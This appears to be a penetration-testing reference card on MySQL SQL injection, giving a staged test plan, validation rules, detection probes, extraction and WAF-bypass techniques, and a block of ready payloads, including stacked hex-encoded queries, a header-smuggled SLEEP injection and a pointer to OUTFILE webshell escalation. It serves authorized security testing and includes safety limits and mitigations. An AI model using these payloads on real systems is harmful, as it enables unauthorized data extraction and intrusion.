# MySQL Injection

`pentesting-web/sql-injection/mysql-injection/README.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/sql-injection/mysql-injection/README.md)

> MySQL-specific SQL injection cheatsheet: fingerprinting, UNION/blind/error-based extraction, WAF-bypass tricks, Full-Text Search BOOLEAN-MODE oracle abuse, and prepared-statement/OUTFILE escalation paths.

## Fire when you see (fingerprints)
- Backend errors mentioning MySQL/MariaDB or information_schema
- version()/@@version banner, @@datadir, user()/system_user() reflected
- MATCH(col) AGAINST('...' IN BOOLEAN MODE) search features (FTS)
- Error responses surfacing XPATH/updatexml strings
- Endpoints taking search keywords, order/column params, or raw string input into queries


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *trigger:* backend error naming MySQL/MariaDB/information_schema, a reflected version()/@@version/@@datadir banner, or a MATCH()AGAINST search feature · *do:* point at the exact param/error on this target (catalog search keyword, order/column param, or raw string sink) · *expect:* MySQL-shaped error or function reflection · *→* pass: P1 · fail: class not present here (try another DB card), stop.
- [P0.2] controlled attacker+victim accounts; proxy on; capture clean baseline of the candidate request (unmodified param value + response timing).

**P1 · Surface mapping**
- [P1.1] enumerate string-into-query sinks — game/catalog search (q=, keywords=, search=), filter and coupon fields, anything reflected into a WHERE/LIKE.
- [P1.2] enumerate order/column params (order=, sort=, column-index) → ORDER BY / column-position injection.
- [P1.3] flag Full-Text Search features — title/game search that redirects-on-match (MATCH..AGAINST ... IN BOOLEAN MODE) = FTS oracle surface.

**P2 · Detection probes**
- [P2.1] *trigger:* reflected/in-band sink · *do:* inject concat('a','b'), version(), database(); then column count via ORDER BY N↑ and UniOn SeLect 1,2,3 · *expect:* concatenated/banner reflection, or error at N+1 / marker rows · *→* pass: P3 · fail: P2.2.
- [P2.2] *trigger:* no reflection · *do:* `' OR SLEEP(5)-- -` (and IF(cond,SLEEP(1),0)) · *expect:* ~5s delay vs baseline · *→* pass: P3 · fail: P2.3. *floor:* one low-value SLEEP, never scaled/looped (DoS).
- [P2.3] *trigger:* boolean-differentiable response · *do:* ascii(substr(version(),1,1))=53 true vs false · *expect:* deterministic content delta · *→* pass: P3 · fail: P2.4.
- [P2.4] *trigger:* verbose errors surface · *do:* updatexml() XPATH oracle (use Payloads block) · *expect:* `XPATH syntax error: '~<data>~///'` leaking the subquery · *→* pass: P3 · fail: P2.5.
- [P2.5] *trigger:* FTS feature (P1.3) · *do:* `AGAINST('+admin*' IN BOOLEAN MODE)` via keywords= · *expect:* match→redirect/200 vs no-match→empty/error delta · *→* pass: P3 · fail: no SQLi surface, stop.

**P3 · Confirmation**
- [P3.1] *do:* run the one-variable twin — SLEEP(0) vs SLEEP(5) (blind), or TRUE vs FALSE predicate (boolean), or updatexml with/without payload (error) — everything else byte-identical · *expect:* only the changed variable flips timing/content/error · *→* pass: P4. Deterministic flip = injection real.

**P4 · Exploitation ladder**
- [P4.1] *do:* UNION schema walk — group_concat(schemata), then tables/columns filtered by table_schema=database() (Exploitation) · *expect:* DB → table → column names · *→* P4.2. *floor:* metadata only.
- [P4.2] *do:* extract ONE row (group_concat+LIMIT 0,1, or blind substr / error-based updatexml OFFSET N) · *expect:* one record returned · *→* P4.3 / P5. *floor:* one redacted record proves access — STOP, no mass dump; third-party PII → stop at the first record.
- [P4.3] *trigger:* no UNION but FTS oracle present · *do:* FTS prefix-enumeration tree (+a*,+b*→aa*/ab*…) to recover one hidden/deleted title · *expect:* char-by-char reconstruction of one private string · *→* P5.

**P5 · Escalation & chaining**
- [P5.1] *trigger:* stacked queries land · *do:* SET @query=0x…; PREPARE/EXECUTE (Payloads block) wrapping a benign SELECT SLEEP · *expect:* stacked statement executes · *→* escalate. *floor:* benign proof only, no writes.
- [P5.2] *trigger:* SHOW GRANTS shows FILE + secure_file_priv permissive · *do:* pivot to mysql-ssrf.md (INTO OUTFILE webshell / LOAD_FILE OOB) · *expect:* FILE-priv primitive available · *→* hand to mysql-ssrf plan. *floor:* OUTFILE RCE is operator-fires + explicit approval; benign canary write only.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture baseline + modified request, the single changed variable, timing deltas / boolean before-after / error string, raw req+resp, HAR, screenshots. Run the 8-gate. Severity = demonstrated ceiling (metadata read < row read < stacked/OUTFILE RCE), never imagined.

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control + evidence ref in this card's Live results and engagement memory — refutations first-class (a WAF-blocked angle saves the next session burning time on dead ground).


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a repeated, baseline-differenced signal from ONE changed variable — a timing delta (`SLEEP(5)` / `IF(cond,SLEEP(1),0)` vs `SLEEP(0)`, several reps), OR a stable boolean content delta (`ascii(substr(version(),1,1))=53` TRUE vs FALSE), OR a MySQL error carrying a planted scalar (`updatexml(null,concat(0x7e,<scalar>,0x7e,'///'),null)` → `XPATH syntax error: '~…~///'`). FTS surface: a redirect(match)-vs-error(no-match) delta from `MATCH()AGAINST('+<prefix>*' IN BOOLEAN MODE)`. Never the real credential table — prove on `version()` / a known scalar / a planted sentinel.
- **Success shapes:** MySQL/MariaDB fingerprint — `error in your SQL syntax`, `concat('a','b')`→`ab`, `version()`/`@@version`/`@@datadir`/`user()` reflection; sleep primitive `SLEEP()`/`BENCHMARK()`; boolean families `substr`/`mid`/`ascii`/`LPAD`/`RPAD`/`LEFT`/`RIGHT`/`INSTR`; error-based `updatexml()` XPATH (`~` = `0x7e` delimiters); FTS BOOLEAN-MODE redirect-vs-error oracle (titles leak even when contents stay hidden); WAF-bypass variants that still fire — case-mangle `UniOn SeLect`, `/**/`-for-space, hex `0x`/`char()` literals, `information_schema`→`mysql.innodb_table_stats`/`sys.*`, no-comma JOIN subqueries, hex `PREPARE`/`EXECUTE`. Reject a lone network blip read as a SLEEP delta (require repeated reps).
- **Benign proof (floor):** one bounded `SLEEP` (never scaled/looped = DoS); one boolean/error oracle on `version()` or one planted/own cell; FTS — recover one hidden prefix then STOP; no mass dump, stop-on-third-party-PII at the first record; `INTO OUTFILE`/UDF chain is operator-fires + explicit approval, benign canary only (hand to `mysql-ssrf.md`).
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: boolean/timing confirmed, no reachable data path = Medium; planted-sentinel / own-row read (proven data path) = High; stacked→`OUTFILE`/UDF RCE or auth bypass via the injection = Critical; scored at the rung shown, never an imagined full dump.
- **Fallback:** clean deterministic oracle (timing / boolean / error-scalar / FTS redirect-vs-error).

**Dedup:** per-input · key = {injectable param × route-template} — each injection sink is its own finding (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Confirm MySQL via functions: concat('a','b'), database(), version(), user(), @@version, @@datadir, rand(), floor(2.9), length(1)
- Detect column count with ORDER BY 1..N or UniOn SeLect 1,2,3...
- Time-based blind probe: ' OR SLEEP(5)-- - (or IF(cond,SLEEP(1),0))
- Boolean one-by-one: substr(version(),X,1)='r', ascii(substr(version(),X,1))=112, mid(version(),X,1)='5'
- Error-based oracle: inject updatexml() to force XPATH error embedding data
- FTS BOOLEAN MODE oracle: AGAINST('+admin*' IN BOOLEAN MODE) -> redirect=match vs error=no-match


## Exploitation
- UNION-based: UniOn Select 1,2,..,group_concat(0x7c,schema_name,0x7c) FROM information_schema.schemata (then tables, columns, data)
- Schema walk: information_schema.tables/columns filtered by table_schema=database(); mysql.user WHERE file_priv='Y'
- Blind extraction families: group_concat()+LIMIT X,1; substr/mid/ascii one-by-one; LPAD/RPAD/LEFT/RIGHT/INSTR 'adding' comparisons
- Error-based exfiltration via updatexml(null, concat(0x7e,(SELECT ...),0x7e,'///'), null) iterating LIMIT 1 OFFSET N
- FTS BOOLEAN MODE: evaluate operators + - * "..." ( ) < > ~ inside quoted string to build presence/prefix oracles and enumerate hidden/deleted titles char-by-char
- Retrieve values without column names via row-comparison: select (select '','')=(SELECT * from demo limit 1); then (select 1,'flaf')=(...)


## Escalation
- Stacked queries -> PREPARE/EXECUTE of hex-encoded query
- INTO OUTFILE primitive for pre-auth RCE (webshell write) when combined with space-bypass / file privileges
- SSRF via MySQL injection (see mysql-ssrf.md)
- FTS prefix enumeration tree: +a*,+b*... then branch aa*/ab* to recover full private strings


## Bypasses
- Inline comment versions: /*! MYSQL Special SQL */, /*!32302 10*/ version-gated
- Case mangling keywords: UniOn SeLect
- Substitute information_schema.tables with mysql.innodb_table_stats / sys.x$schema_flattened_keys / sys.schema_table_statistics to dodge WAF
- Prepared statements from hex: SET @query=0x...; PREPARE stmt FROM @query; EXECUTE stmt
- No-comma injection via subquery JOINs: union select * from (select 1)UT1 JOIN (SELECT table_name FROM mysql.innodb_table_stats)UT2 on 1=1
- No-spaces via /**/ (MySQL treats it as whitespace+comment) to beat sscanf %128s / space-stripping filters: ' /**/OR/**/SLEEP(5)-- /**/-'
- FTS sanitizer bypass: boundary-trim preserving wildcard (prefix*ZZ) and early-break token stuffing (&&&&& +jack*ZZ)
- Prepared statements do NOT stop semantic abuse of REGEXP/search operators (REGEXP '.*' stays permissive)


## Payloads
```
Ultimate polyglot: IF(SUBSTR(@@version,1,1)<5,BENCHMARK(2000000,SHA1(0xDE7EC71F1)),SLEEP(1))/*'XOR(...)OR'|"XOR(...)OR"*/"
' or 1=1-- -
0); SET @query = 0x53454c45435420534c454550283129; PREPARE stmt FROM @query; EXECUTE stmt; #
-1' union select * from (select 1)UT1 JOIN (SELECT table_name FROM mysql.innodb_table_stats)UT2 on 1=1#
Authorization: Bearer AAAAAA'/**/OR/**/SLEEP(5)--/**/-'
keywords=%26%26%26%26%26+%2B{FUZZ}*xD  (FTS boolean oracle, URL-encoded)
updatexml(null, concat(0x7e, IFNULL((SELECT name FROM project_state LIMIT 1 OFFSET 0),'NULL'), 0x7e,'///'), null)
```


## Tools
- sqlmap
- sqlmap_to_unicode_template
- PayloadsAllTheThings MySQL Injection cheatsheet


## Notes
- Hex/char encoding helpers: hex(), conv(hex(x),16,10), char(114,101,...), 0x72 literals to avoid quotes
- MySQL history/other executions readable in sys.x$statement_analysis
- FTS titles leak while contents do not when visibility checks run only after preliminary MATCH on subject
- Mitigation: IN NATURAL LANGUAGE MODE, strip boolean operators per-token w/o early break, apply authz before MATCH, unify empty vs non-empty responses


## Related
- mysql-ssrf.md (SSRF via MySQL injection)
- MySQL File RCE / INTO OUTFILE
- PostgreSQL to_tsquery/websearch_to_tsquery, MSSQL/Oracle/Db2 CONTAINS (analogous FTS operator parsing)
